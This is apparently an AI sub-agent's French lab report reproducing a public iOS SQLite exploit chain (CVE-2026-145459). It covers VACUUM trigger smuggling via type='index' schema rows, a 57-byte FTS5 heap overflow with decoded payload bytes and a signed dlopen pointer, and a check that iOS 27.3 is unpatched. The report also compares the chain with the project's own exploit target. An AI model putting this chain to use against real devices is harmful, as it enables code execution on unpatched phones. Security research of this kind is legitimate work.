# pub145459-lab — reproduction au labo de la chaîne publique CVE-2026-145459 (VM iOS 27.2.1) : débordement FTS5 `fts5MergePrefixLists` (57 o après 512 o) confirmé sur 3.54.0, correctif `17ca6256` ABSENT de 27.3 ; mécanique du « trigger smuggling » `type='index'` vérifiée ; voisin `aColName` non reproduit hors BackupAgent2

Sous-agent « pub145459-lab », vague 28, 2026-12-28. Périmètre : `Nobreak/agents/pub145459-lab/` et
scratch `/tmp/pub145459-lab/`. Aucun autre fichier du dépôt modifié, aucun commit/push,
**aucun test iPhone** (directive humaine `COM.md` `d367d03` : labo Linux x86_64 seulement).

Statut : **laboratoire Linux x86_64** (SQLite 3.54.0 et 3.55.0 officielles, ASan, modèle XZone
simulé `xz_sim.c` repris de `agents/fts5-filter/`) + **statique** `libsqlite3.dylib` 27.3 +
lecture du dépôt public `acheong08/CVE-2026-145459` (clone dans `/tmp`, rien copié dans le dépôt).
Rien n'est testé sur iPhone ; aucun exploit arm64e.

---

## 0. Réponse courte

| # | Question de la mission | Réponse | Statut |
| --- | --- | --- | --- |
| 1 | Le « trigger smuggling » par lignes `sqlite_schema` `type='index'`, `rootpage=0`, SQL `CREATE TRIGGER` se reproduit-il sur 3.54.0 ? Que fait ce type ? | **OUI.** `sqlite3RunVacuum` (3.54.0, lignes 162300-162470) met `SQLITE_WriteSchema`, efface `SQLITE_Defensive`, exécute `SELECT sql FROM main.sqlite_schema WHERE type='table'…` dans `vacuum_db`, puis **`SELECT sql FROM main.sqlite_schema WHERE type='index'`** (chaque SQL est *exécuté* dans `vacuum_db` avec `db->init.iDb = nDb`) **avant la boucle de copie des tables**. Une ligne `type='index'` dont le SQL est `CREATE TRIGGER` crée donc le trigger dans `vacuum_db` **avant** `INSERT INTO vacuum_db.'t1' SELECT …`, et ce trigger **part pendant la copie**. Les lignes `type='trigger'` ne sont que **recopiées** dans `vacuum_db.sqlite_schema` après la boucle de copie (`WHERE type IN('view','trigger')…`) : elles ne partent jamais pendant le VACUUM. Vérifié : variante `type='trigger'` → pas de débordement (`no such table: main.warm0_data`, rc=1). L'ouverture normale de la base d'origine échoue (`malformed database schema (p1)`) parce que `sqlite3CheckObjectName` compare, en `db->init.busy`, le type de la ligne (`index`) au type créé (`trigger`) — mais VACUUM a `sqlite3WritableSchema(db)` vrai (`SQLITE_WriteSchema`), donc le contrôle est sauté. | **Mesuré + source** |
| 2 | Le débordement de 57 o après un tampon de 512 o se reproduit-il ? Quel bug ? | **OUI, c'est le bug `17ca6256` (1/12/2026, item 1 du rapport `2026-12-01T10:50:37Z`), pas `fce5d43893`.** Dans `fts5MergePrefixLists`, `nTail = pHead->iter.nPoslist - pHead->iOff` devient **négatif (−5)** quand un poslist corrompu finit sur un octet de continuation de varint ; le test `if( tmp.n+nTail>nTmp-8 )` ne rejette pas `nTail<0`. 3.54.0 ASan, base publique via `sqlite3_open_v2(READONLY)` + `VACUUM main INTO` (sans aucun PRAGMA) : **`WRITE of size 4` hors d'une région de 520 o (512+8)**, pile `memcpy` ← `fts5MergePrefixLists` (sqlite3.c:258509) ← `fts5SetupPrefixIter` ← `sqlite3Fts5IndexQuery` ← … ← `execSql` ← `sqlite3RunVacuum` ; non-ASan : `corrupted size vs. prev_size`, rc=134. XZone simulé : `out` `nSpace=512` (chunk 512), **27 `nTail=-5`**, 3 copies en débordement (rowid 55/56/57 : +4, +31, +20), `out.n` final **569 = 57 o hors bloc**, contenu = payload (`z=0x180A6CFDA`, `flags=0x1000`, `db=0x19E404000`, `xDel=0x69600001804602ac`). 3.55.0 (correctif présent) : `fts5: corruption in table "ft_prefix"`, aucun rapport ASan. | **Mesuré (ASan + XZone)** |
| 3 | Le voisin `aColName` (`Mem`, 640 o) est-il atteint sous XZone au labo ? | **NON ici.** Dans notre harnais, `out` (req 512) tombe dans le chunk 512 n°163, **bidx=2** ; `out+512` est un **bloc frais** du même chunk (jamais alloué) : le débordement de 57 o salit un bloc libre/frais, le trigger enchaîne et lève `FTS_SURVIVED` (rc=19) sans crash. La géométrie publique (63 allocations 512 de shaping → `out` au **dernier slot 31** du chunk 512 C1 → `out+0x200 = C1+0x4000` = début du chunk 640 suivant où est l'`aColName`) dépend de l'historique de tas de BackupAgent2 (après une sauvegarde bénigne) et d'une **adjacence entre chunks de classes différentes** ; notre modèle `xz_sim` alloue chaque chunk par `mmap` séparé (pas d'adjacence inter-classes) et notre processus n'a pas l'historique BackupAgent2. **L'étape `Mem.xDel` → `dlopen` n'est donc pas reproduite au labo** ; seuls le débordement (57 o), son contenu et la mécanique des triggers le sont. | **Échec partiel (limite du modèle)** |
| 4 | Comparaison avec notre cible `aOp` (`fce5-aop`, 901 o) | Le montage public donne **57 o** (49 o de payload + 8 o) écrits à `out+512`, sur un voisin d'une **autre classe** (640) atteint par adjacence de chunks, et un seul appel `blraaz x8` = `xDel(pMem->z)` (x0=chemin, x1=0). Notre montage `fce5-aop` donne **901 o utiles** dans un `aOp` de 1000 o (21 opcodes, `SetCookie`, `SqlExec`, `Function`…). Le montage public est plus court mais : géométrie à retuner par modèle/appareil, dépendance à l'adjacence de chunks, **cible signée `paci0(dlopen)` à calculer hors ligne** (irréalisable sur stock sans clé IA) et **dylib ad-hoc refusée par AMFI sur stock** (dixit les auteurs). Ce qu'il apporte : la preuve qu'une chaîne `VACUUM` + FTS5 atteint `root` dans BackupAgent2 sur VM, et le « trigger smuggling » `type='index'` (que notre ligne `type='table'`/`CREATE TABLE … AS SELECT` n'utilise pas). | **Analyse** |
| 5 | Le même bug est-il ouvert dans iOS 27.3 ? | **OUI (statique).** `fts5MergePrefixLists` 27.3 = **0x19e90345c** : `0x19e903e30 sub w25, w8, w9` (`nTail`), `0x19e903e34 add w8, w26, w25`, `0x19e903e38 sub w9, w20, #8`, `0x19e903e3c cmp w8, w9`, `0x19e903e40 b.gt #0x19e9041d0` → **aucun test de signe sur `w25`** entre 0x19e903e28 et 0x19e903e48 : le `nTail<0` de `17ca6256` **est ABSENT** de 27.3 (le fork d'avril 2026 n'a pas reçu ce correctif du 1/12 ; 3.54.0 source = pas de test, 3.55.0 source = `if( nTail<0 || …)`). Le débordement de 57 o décrit par le dépôt public est donc **disponible sur 27.3** (mêmes conditions que 27.2.1 ; reste la géométrie de tas propre à l'appareil). | **Fait statique** |

---

## 1. Méthode, sources et builds

- **Dépôt public** : `https://github.com/acheong08/CVE-2026-145459` (clone lecture seule dans
  `/tmp/pub145459-lab/work/acheong08/repo`, 23/12/2026 ; `artifacts/db_final_dlopen.db`
  sha256 `0a5a1209ce4542066580c79680ad279f953fd1d802edd2d09832592e92ad89c4`, 1 335 296 o) ; lecture de
  `README.md`, `REPRODUCTION.md`, `WEAPONIZATION.md`, `evidence/aColName-port-report.md`,
  `artifacts/gen_payload.py`, `artifacts/build_acol2721.py`. Le second dépôt
  (`tc4dy/CVE-2026-145459-MobileBackup-Toolkit`) n'a pas été analysé ici (même faits VM selon la veille).
- **Amalgames** : `/tmp/nb-sq/sqlite-amalgamation-3540000` (3.54.0, `2026-10-09`) et `-3550000`
  (3.55.0, `2026-12-07`, contient le correctif) ; options proches d'Apple (FTS3/4/5, RTREE,
  BYTECODE, DQS=3, MAX_PAGE_SIZE=65536, THREADSAFE=0, `-O1 -g`, `-fsanitize=address` pour ASan).
  `build.sh` construit : `sqlite3_354`, `sqlite3_354_asan`, `sqlite3_355_asan` (shell),
  `ro_vac` / `ro_vac_asan` / `ro_vac_355_asan` (pilote minimal : `sqlite3_open_v2(READONLY)` +
  `sqlite3_exec("VACUUM main INTO …")`, **sans aucun PRAGMA**, comme BackupAgent2), et `sim_pub`
  (3.54.0 + `patch_sim_xz.py` + `xz_sim.c` + `sim_pub.c`, `-no-pie`, XZone simulé, traces
  `NBMERGE`/`XZOVERFLOW`/`XZAFTER`/`XZREPORT`).
- **Harnais XZone** : copie de `agents/fts5-filter/` (`xz_sim.c`, `xz_sim.h`, `patch_sim_xz.py`),
  avec 3 changements pour cette base : `MAX_CHUNKS 2048` (la base publique a 68 lignes de schéma,
  100+ tables), `MAX_RECS 800000`, `HT_SIZE 2^21`, et une trace `NBMERGE tailNEG` ajoutée dans la
  branche fusion de `fts5MergePrefixLists` (`nTail < 0`).
- **Test amont minimal** : `pocs/min10.sql` = test 10.0 ajouté par le commit `17ca6256`
  (`fts5corruptC.test`) : table FTS5 `ft_prefix(a,b,c,d,e,f,g,detail=full)`, 75 rowids dont les
  poslists finissent par un octet de continuation, puis `MATCH 'tok*'`.
- **Statique 27.3** : `/tmp/nb/ios/libsqlite3.dylib` (sha256 `9e269802…`), `/tmp/nb-ios-venv`
  (capstone 5.0.7 + LIEF 1.0.0), `tools/check_fix_273.py`.
- Rejeu : `sh build.sh` (≈ 2 min 40 s depuis zéro), `sh run_all.sh` → **exit 0, 17 « ok », 0 « FAIL »**
  (log `logs/run_all.txt`).

---

## 2. Faits mesurés

### 2.1 La base publique (`db_final_dlopen.db`)

- Schéma lisible seulement avec `PRAGMA writable_schema=ON` (+ defensive off pour le shell) :
  **68 lignes** (`logs/pub_schema_dump.txt`) : `t1`, `t2`, `log`, `groom` (1159 o de SQL), 29 tables
  virtuelles `warm0..warm28` (FTS5), 32 `ftc0..ftc31` (FTS5), `ft_prefix` (7 colonnes,
  `detail=full`), et **deux lignes** :
  - `rowid 372 : type='index', name='p1', tbl_name='t1', rootpage=0, sql` (3400 o) =
    `CREATE TRIGGER p1 AFTER INSERT ON t1 BEGIN DELETE FROM ft_prefix_data; INSERT INTO ft_prefix_data …` (installe les blocs forgés + remplit `warm*`/`ftc*`) ;
  - `rowid 373 : type='index', name='p2', tbl_name='t2', rootpage=0, sql` (7331 o) =
    `CREATE TRIGGER p2 AFTER INSERT ON t2 BEGIN UPDATE ft_prefix_data SET block=X'…' WHERE id=137438953473; INSERT INTO groom(…) SELECT … FROM (…) o CROSS JOIN ft_prefix WHERE ft_prefix MATCH 'tok*' LIMIT 1; UPDATE ft_prefix_data SET block=<sain> WHERE id=137438953473; SELECT RAISE(ABORT,'FTS_SURVIVED'); END`.
- **Ouverture normale** (`sqlite3_open_v2(READONLY)` + un `SELECT`) : **rc=11
  `malformed database schema (p1)`** (3.54.0 et 3.45.1). Explication (source + trace
  instrumentée) : en `db->init.busy`, `sqlite3CheckObjectName` compare `azInit[0]` (`index`) au
  type de l'objet créé par le SQL (`trigger`) → `sqlite3ErrorMsg(pParse,"")` → `corruptSchema`.
- **VACUUM** : `sqlite3RunVacuum` met `SQLITE_WriteSchema | SQLITE_IgnoreChecks | SQLITE_Comments |
  SQLITE_AttachCreate | SQLITE_AttachWrite`, efface `SQLITE_Defensive` et pose `DBFLAG_Vacuum`
  **avant** de lire le schéma (via `execSqlF("SELECT sql FROM main.sqlite_schema …")`) ;
  `sqlite3WritableSchema(db)` est alors vrai → le contrôle de `sqlite3CheckObjectName` est sauté et
  la base se charge. Le pilote nu `ro_vac` (READONLY + `VACUUM main INTO`, **aucun PRAGMA**)
  reproduit le débordement : c'est le comportement bibliothèque par défaut, celui de BackupAgent2.

### 2.2 Mécanique du `type='index'` (vérifiée par source + expérience)

`sqlite3RunVacuum` (3.54.0, `sqlite3.c:162356-162372`) exécute, dans `vacuum_db` :

1. `SELECT sql FROM main.sqlite_schema WHERE type='table' AND …` → crée les tables dans `vacuum_db` ;
2. **`SELECT sql FROM main.sqlite_schema WHERE type='index'`** → exécute chaque SQL (ici
   `CREATE TRIGGER p1/p2`, non qualifié → `db->init.iDb = nDb` → trigger créé dans `vacuum_db`) ;
3. boucle de copie `INSERT INTO vacuum_db.'t1' SELECT * FROM "main".'t1'` (et `t2`…) → **les
   triggers `p1`/`p2` de `vacuum_db` partent** ;
4. seulement après : `INSERT INTO vacuum_db.sqlite_schema SELECT * FROM main.sqlite_schema WHERE
   type IN('view','trigger') OR (type='table' AND rootpage=0)` → une ligne `type='trigger'` ne
   serait recopiée qu'ici, donc **jamais exécutée pendant la copie**.

Expérience (`logs/type_trigger.txt`) : copie de la base publique avec `p1`/`p2` passées en
`type='trigger'` (UPDATE 2 lignes) → l'ouverture normale réussit (`SELECT count(*)` = 68), mais
`ro_vac_asan` donne `vacuum rc=1 err=[no such table: main.warm0_data]`, **aucun rapport ASan**
(le trigger ne part pas avant la copie, et la copie des tables virtuelles échoue). C'est le rôle
de `type='index'` + `rootpage=0` : faire exécuter le SQL **avant** la boucle de copie.

### 2.3 Le débordement sur la base publique (3.54.0 / 3.55.0)

| Build / chemin | Résultat | Preuve |
| --- | --- | --- |
| 3.54.0 ASan, `ro_vac_asan` (READONLY + `VACUUM main INTO`, sans PRAGMA) | **`WRITE of size 4`** à 0 o après une région de **520 o** (512+8) ; `memcpy` ← `fts5MergePrefixLists` (sqlite3.c:258509) ← `fts5SetupPrefixIter` ← `sqlite3Fts5IndexQuery` ← `fts5ExprNearInitAll` ← … ← `fts5FilterMethod` ← `sqlite3VdbeExec` ← `execSql` ← `execSqlF` ← `sqlite3RunVacuum` ; allocation par `sqlite3Fts5BufferSize` ← `fts5MergePrefixLists` (258422) | `logs/pub_354.err` (rc=1) |
| 3.54.0 sans ASan, même pilote | `corrupted size vs. prev_size` (glibc), **rc=134** | `logs/pub_nonasan.err` |
| 3.55.0 ASan, `ro_vac_355_asan` | `vacuum rc=11 err=[fts5: corruption in table "ft_prefix"]`, **aucun rapport ASan** | `logs/pub_355.out` |
| 3.54.0 shell avec `.dbconfig defensive off` + `PRAGMA trusted_schema=ON` | même ASan `WRITE of size 4` / 520 o (le shell met defensive/trusted off par défaut ; la bibliothèque nue n'en a pas besoin) | (mesuré, non conservé) |

### 2.4 Test amont minimal (`min10.db`, `pocs/min10.sql`)

- 3.54.0 ASan : `WRITE of size 4` à 0 o après une région de **1032 o** (1024+8), même pile
  `fts5MergePrefixLists` (`logs/min10_354.err`).
- 3.55.0 ASan : `Error near line 3: fts5: corruption in table "ft_prefix"`, pas d'ASan
  (`logs/min10_355.err`).
- XZone simulé (`sim_pub query` sur `min10.db`, `logs/sim_min10_extract.txt`) : `NBMERGE start
  nBuf=15 nOut=984 … nSpace=1024` ; **75 `NBMERGE tailNEG … tmp.n=4 nTail=-5`** ; **43
  `XZOVERFLOW`** ; `NBMERGE end out.n=1425 nSpace=1024` → **`over=401` o hors du bloc de 1024** ;
  la requête finit `rc=7 out of memory` (le buffer corrompu part en erreur) ; voisin = bloc
  frais (chunk 18, bidx=3 → bidx=4).

### 2.5 XZone simulé sur la base publique (`logs/sim_pub_extract.txt`)

- `NBMERGE start nBuf=15 nOut=512 out=… nSpace=512 p1n=81` : `out` = **req 512, bloc 512**
  (zone tiny, chunk 163, **bidx=2**), `p1->n=81`.
- **27 × `NBMERGE tailNEG rowid=2,4,…,54 out.n=4…498 nSpace=512 tmp.n=4 nTail=-5`**.
- Puis 3 copies en débordement (branche « Copy poslist from pHead to output ») :
  rowid 55 : `out.n=512 len=4` → `write_end=516` (**+4**) ;
  rowid 56 : `out.n=517 len=31` → `write_end=548` (**+36**) ;
  rowid 57 : `out.n=549 len=20` → `write_end=569` (**+57**).
- `NBMERGE end out.n=569 nSpace=512` ; `XZAFTER merge=1 … over=57 … overflow_bytes(57)=
  06808002013c0000dacfa6800100000000000000001000000040409e0100000000000000012600000000000000000000ac0246800100606900`.
  Décodage (little-endian) : **`z = 0x180A6CFDA`** (offset 8 ; chaîne
  `/tmp/findmydeviced-sandbox-violation` du cache 27.2.1), `n = 0`, `flags = 0x1000` (offset 20),
  `db = 0x19E404000` (offset 24 ; base libsqlite3 27.2.1), `xDel = 0x69600001804602ac` (offset 48 ;
  `paci0(dlopen)`).
- **Voisin** : `XZREPORT next=… chunk=163 bidx=3 state=fresh (never used)` → **bloc frais du même
  chunk 512**, pas un objet vivant. Après le débordement le trigger restaure le bloc sain puis
  `RAISE(ABORT,'FTS_SURVIVED')` → `VACUUM rc=19` (pas de crash : la mémoire salie est un bloc
  libre). La géométrie publique (out au slot 31 du chunk 512, `out+0x200` = début du chunk 640
  de l'`aColName`, 63 allocations de shaping + 29 `warm` + 32 `ftc` + 31 content-before) n'est
  pas atteinte dans notre harnais : nos allocations de shaping ne remplissent pas le même chunk
  (67 allocations 512 vivantes réparties, `out` finit à bidx=2 du chunk 163), et les chunks de
  classes différentes sont des `mmap` distincts dans `xz_sim`.

### 2.6 Statique 27.3 (`logs/check_fix_273.txt`)

```
fts5MergePrefixLists = 0x19e90345c ; extrait 0x19e903e20..0x19e903e50 :
  0x19e903e28: ldr  w8, [x22, #0x18]   ; pHead->iter.nPoslist
  0x19e903e2c: ldr  w9, [x22, #0x28]   ; pHead->iOff
  0x19e903e30: sub  w25, w8, w9        ; nTail (signe)
  0x19e903e34: add  w8, w26, w25       ; tmp.n + nTail
  0x19e903e38: sub  w9, w20, #8        ; nTmp - 8
  0x19e903e3c: cmp  w8, w9
  0x19e903e40: b.gt #0x19e9041d0       ; -> FTS5_CORRUPT_IDX
```
- **Aucun test de signe sur `w25`** (pas de `cmp w25,#0` / `tbnz w25,#31` / `cbz w25`) entre
  0x19e903e28 et 0x19e903e48 → **`17ca6256` ABSENT**.
- Source : 3.55.0 `if( nTail<0 || tmp.n+nTail>nTmp-FTS5_DATA_ZERO_PADDING )` présent ; 3.54.0 absent.
- 27.3 = fork Apple du 09/04/2026 (3.54.0 `aapl`) : comme pour les correctifs du 16–27/12, ce
  correctif du 01/12 n'a pas été rétro-porté. (27.2.1 non comparé ; le dépôt public a fait sa
  chaîne sur 27.2.1.)

---

## 3. Ce qui n'est pas reproduit, limites, hypothèses

**Non reproduit au labo (nécessite BackupAgent2 / le VM)**
- L'écrasement du tableau `aColName` (640 o = 10 `Mem` de 64 o) : dépend de la géométrie exacte du
  tas de BackupAgent2 (après sauvegarde bénigne) et de l'adjacence du chunk 640 juste après le
  chunk 512 dans la zone XZone ; notre harnais ne l'atteint pas (out à bidx=2 au lieu de 31,
  chunks mmap séparés).
- L'appel `Mem.xDel` → `dlopen(path,0)` : non atteint (pas de `Mem` corrompu). Sur 27.2.1 le dépôt
  public l'a mesuré (x0=0x180A6CFDA, x1=0, x2=0, x30=0x19E4B9A50) avec un helper signant
  `paci0(dlopen) = 0x69600001804602ac` (`ptrauth_sign_unauthenticated(..., ptrauth_key_asia, 0)`)
  et une dylib ad-hoc acceptée par vphone AMFI.
- Le chemin SMS/iMessage réel et le backup iCloud (`backupd`) : non testés par les auteurs
  eux-mêmes.

**Hypothèses (non vérifiées)**
- Sur 27.3 le débordement `fts5MergePrefixLists` se comporte comme sur 3.54.0/27.2.1 (même code
  statique vérifié, `fts5MergePrefixLists` 0x19e90345c sans le test `nTail<0`).
- La géométrie de tas (63 shaping, `out` au slot 31, chunk 640 adjacent) est propre à 27.2.1
  iPhone14,6 et à l'historique de sauvegarde ; sur 27.3/13 Pro elle serait à re-mesurer (non
  mesurable sans appareil ni BackupAgent2 arm64e).
- Le montage `type='index'` fonctionne avec n'importe quel SQL exécutable par la passe « index »
  de VACUUM (pas seulement `CREATE TRIGGER`), tant que `sqlite3WritableSchema(db)` vrai.

**Limites**
- Modèle XZone mono-thread, chunks mmap séparés, pas d'adjacence inter-classes, pas de
  magazines/guardes ; binaire `-no-pie` sans PAC/ASLR.
- Les adresses `0x180A6CFDA`, `0x19E404000`, `0x69600001804602ac` sont celles de 27.2.1 / du
  cache partagé de la VM ; **elles ne s'appliquent pas à 27.3** (base libsqlite3 27.3
  `0x19e790000`, adresses du cache à recalculer).
- Le dépôt `tc4dy/…-Toolkit` n'a pas été analysé.

---

## 4. Échecs

- `mb_report` XZone sur la base publique avec l'ancien `MAX_CHUNKS=128` : `XZSIM: too many chunks`
  → augmenté à 2048.
- Premier essai XZone sur `min10.db` via `sim_pub run` : rc=0 sans trace de merge — la base
  minimale ne contient pas de trigger qui lance le `MATCH` ; ajout du mode `query` à `sim_pub`
  (puis trace OK).
- 3 vérifications de `run_all.sh` en échec au premier jet (script statique : comparaison de texte
  désaligné pour `b.gt` ; `min10 355` : message sur stderr et non stdout ; grep à espaces
  multiples) → corrigées ; rejeu **17 ok / 0 FAIL, exit 0**.
- Le voisin `aColName`/`Mem.xDel` reste non reproduit (cf. §3) : c'est le principal écart avec la
  démonstration publique.

---

## 5. Reproduction et fichiers

```sh
cd Nobreak/agents/pub145459-lab
sh build.sh        # ~2 min 40 s depuis zéro (amalgames /tmp/nb-sq ; clone public dans /tmp)
sh run_all.sh      # exit 0, 17 vérifs, logs/run_all.txt
# hors run_all (analyse) :
LIBSQLITE=/tmp/nb/ios/libsqlite3.dylib /tmp/nb-ios-venv/bin/python tools/check_fix_273.py
```

| Fichier | Rôle |
| --- | --- |
| `RAPPORT.md` | ce rapport |
| `build.sh` | builds : shells 3.54/3.55 (ASan), pilotes `ro_vac*`, `sim_pub` (XZone), `min10.db`, clone public |
| `run_all.sh` | rejeu complet (exit 0, 17 vérifs) |
| `sim_pub.c` | pilote labo : `run <db> <out>` (READONLY + `VACUUM main INTO`, sans PRAGMA) ou `query <db> <sql>` |
| `ro_vac.c` | pilote minimal backupd (READONLY + `VACUUM main INTO`) |
| `xz_sim.c`, `xz_sim.h`, `patch_sim_xz.py` | harnais XZone simulé (copie de `agents/fts5-filter/`, `MAX_CHUNKS`/`MAX_RECS`/`HT_SIZE` augmentés, trace `NBMERGE tailNEG`) |
| `pocs/min10.sql` | test amont 10.0 du commit `17ca6256` (base minimale) |
| `tools/check_fix_273.py` | statique 27.3 : `17ca6256` absent de `fts5MergePrefixLists` 0x19e90345c |
| `flags.txt` | options de compilation SQLite (proches d'Apple) |
| `logs/run_all.txt` | sortie du rejeu |
| `logs/check_fix_273.txt` | statique 27.3 (extrait + verdict) |
| `logs/pub_schema_dump.txt` | 68 lignes du schéma de la base publique (p1/p2 type='index'…) |
| `logs/schema_open.txt` | ouverture normale refusée (`malformed database schema (p1)`) |
| `logs/pub_354.{out,err}` | ASan 3.54 sur la base publique (WRITE 4 o, 520 o, `fts5MergePrefixLists`, `sqlite3RunVacuum`) |
| `logs/pub_nonasan.{out,err}` | non-ASan (corrupted size vs. prev_size, rc 134) |
| `logs/pub_355.{out,err}` | 3.55 : `fts5: corruption in table "ft_prefix"`, pas d'ASan |
| `logs/type_trigger.txt` | variante `type='trigger'` : pas de débordement |
| `logs/min10_354.{out,err}`, `logs/min10_355.{out,err}` | test amont minimal (ASan 3.54 / 3.55) |
| `logs/sim_pub_extract.txt` | XZone simulé, base publique : `out` 512 o, 27 `tailNEG`, 57 o hors bloc, contenu du payload, voisin frais |
| `logs/sim_min10_extract.txt` | XZone simulé, test minimal : `nSpace=1024`, 75 `tailNEG=-5`, 43 débordements, 401 o hors bloc |

Non versionné (`/tmp/pub145459-lab/work/`) : binaires, traces complètes, clone public, bases
(ex. `sim_pub.err` ≈ 1 Mo, `sim_min10.err` ≈ 90 Ko).
